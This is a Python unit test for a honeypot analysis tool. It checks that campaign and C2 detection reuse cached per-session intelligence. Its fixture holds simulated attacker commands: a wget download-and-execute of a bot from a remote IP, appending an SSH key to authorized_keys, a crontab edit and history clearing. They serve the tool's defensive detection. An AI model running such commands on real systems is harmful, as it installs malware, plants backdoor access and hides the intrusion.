# SPDX-License-Identifier: GPL-2.0-or-later
# Copyright (C) 2026 The LanPulse authors
"""Campaigns and C2 reuse per-session evidence instead of re-reading every command on each request."""
import json
import os
import pathlib
import sys
import tempfile
import types
import unittest
from unittest import mock

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)
sys.path.insert(0, os.path.join(ROOT, "tests"))

import honeyanalysis as ha  # noqa: E402
from test_honeyanalysis import FakeHp  # noqa: E402

KEY = ("ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC7" + "A" * 300 + " bot")


class SessionIntelCache(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        nm = types.SimpleNamespace(args=types.SimpleNamespace(demo=False), data_dir=pathlib.Path(self.tmp.name),
                                   notify_plain=lambda *a: None)
        self.h = ha.HoneyAnalysis(nm, FakeHp())
        cmds = ["cd /tmp; wget http://45.9.148.77/bot -O x", "chmod +x x", "./x", "crontab -e",
                "echo '%s' >> ~/.ssh/authorized_keys" % KEY, "history -c"]
        for i, ip in enumerate(("198.51.100.20", "203.0.113.9", "192.0.2.44")):
            self.h.add_session({"session": "s%d" % i, "ip": ip, "port": 22, "proto": "ssh", "sensor": "pi",
                                "hassh": "abc", "logins": [{"u": "root", "p": "x", "ok": True}], "commands": cmds})

    def tearDown(self):
        self.h.db.close()
        self.tmp.cleanup()

    def cached_rows(self):
        return self.h.db.execute("SELECT COUNT(*) FROM session_intel").fetchone()[0]

    def test_ingest_fills_the_cache(self):
        self.assertEqual(self.cached_rows(), 3)

    def test_results_match_a_fresh_computation(self):
        warm_campaigns, warm_c2 = self.h.campaigns(24), self.h.c2_intelligence(24)
        self.h.db.execute("DELETE FROM session_intel")
        self.assertEqual(self.h.campaigns(24), warm_campaigns)
        self.assertEqual(self.h.c2_intelligence(24), warm_c2)
        kinds = {c["kind"] for c in warm_campaigns["campaigns"]}
        self.assertIn("SSH key fingerprint", kinds)
        self.assertIn("Behavior pattern", kinds)
        self.assertTrue(any(c["value"] == "45.9.148.77" for c in warm_c2["candidates"]))

    def test_cached_views_do_not_rescan_commands(self):
        self.h.campaigns(24)
        with mock.patch.object(ha, "classify_command", side_effect=AssertionError("rescanned")), \
                mock.patch.object(ha, "find_iocs", side_effect=AssertionError("rescanned")):
            self.h.campaigns(24)
            self.h.c2_intelligence(24)

    def test_changed_commands_are_recomputed(self):
        self.h.db.execute("UPDATE sessions SET commands=? WHERE id='s0'", (json.dumps(["uname -a"]),))
        self.h.db.commit()
        self.h.campaigns(24)
        data = json.loads(self.h.db.execute("SELECT data FROM session_intel WHERE id='s0'").fetchone()[0])
        self.assertEqual(data["behavior"], [])

    def test_warm_and_prune(self):
        self.h.db.execute("DELETE FROM session_intel")
        self.h.warm_intel()
        self.assertEqual(self.cached_rows(), 3)
        self.h.db.execute("DELETE FROM sessions WHERE id='s1'")
        self.h.prune()
        self.assertEqual(self.cached_rows(), 2)


if __name__ == "__main__":
    unittest.main()
